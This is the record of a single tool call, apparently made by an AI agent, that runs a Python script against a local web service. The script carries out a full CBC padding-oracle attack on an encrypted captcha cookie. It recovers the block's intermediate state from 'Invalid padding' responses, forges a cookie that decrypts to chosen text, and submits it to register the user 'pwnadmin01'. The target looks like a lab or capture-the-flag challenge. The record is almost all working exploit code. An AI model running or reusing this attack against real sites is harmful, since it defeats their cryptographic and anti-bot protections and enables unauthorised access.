# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.error, http.cookiejar, base64, urllib.parse, re\n\nBASE = 'http://127.0.0.1:32883/'\nUSER = 'pwnadmin01'\n\ncj = http.cookiejar.CookieJar()\nop = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\nhtml = op.open(BASE, timeout=10).read().decode()\ncsrf = re.search(r'name=\"csrf_token\"[^\u003e]*value=\"([^\"]+)\"', html).group(1)\ncap = next(c.value for c in cj if c.name == 'captcha')\nraw = bytearray(base64.b64decode(cap))\nC1 = bytes(raw[0:16]); C2 = bytes(raw[16:32])\nprint('csrf:', csrf)\n\ndef post(cookie_val, captext):\n    data = urllib.parse.urlencode({'csrf_token': csrf, 'username': USER, 'captcha': captext}).encode()\n    rq = urllib.request.Request(BASE, data=data, method='POST')\n    rq.add_header('Cookie', 'captcha=' + cookie_val)\n    try:\n        rr = op.open(rq, timeout=10)\n        return rr.status, rr.read().decode()\n    except urllib.error.HTTPError as e:\n        return e.code, e.read().decode()\n\ndef is_padok(cookie_val):\n    return 'Invalid padding' not in post(cookie_val, 'AAAA')[1]\n\n# solve D(C2)\nprev = bytearray(C1); inter = bytearray(16)\nfor i in range(15, -1, -1):\n    pad = 16 - i\n    for k in range(i+1, 16):\n        prev[k] = inter[k] ^ pad\n    hits = [g for g in range(256) if (prev.__setitem__(i, g) or is_padok(base64.b64encode(bytes(prev)+C2).decode()))]\n    if pad == 1:\n        cands = []\n        for g in hits:\n            prev[i] = g; prev[i-1] = C1[i-1] ^ 0xFF\n            if is_padok(base64.b64encode(bytes(prev)+C2).decode()):\n                cands.append(g)\n        g = cands[0]\n    else:\n        g = hits[0]\n    inter[i] = g ^ pad\nprint('D(C2):', bytes(inter).hex())\n\n# forge: ciphertext [X, C2], X = D(C2) XOR P_want -\u003e last block plaintext = P_want\nP_want = b'FORGE' + b'\\x0b'*11\nX = bytes(a ^ b for a, b in zip(inter, P_want))\nforge_cookie = base64.b64encode(X + C2).decode()\nprint('forged cookie:', forge_cookie)\nst, b = post(forge_cookie, 'FORGE')\nprint('submit status:', st)\ntxt = re.sub(r'\u003c[^\u003e]+\u003e', ' ', b)\nprint('body:', txt[:600])\nEOF","timeout":900},"identifier":"forge_submit_register"}
```

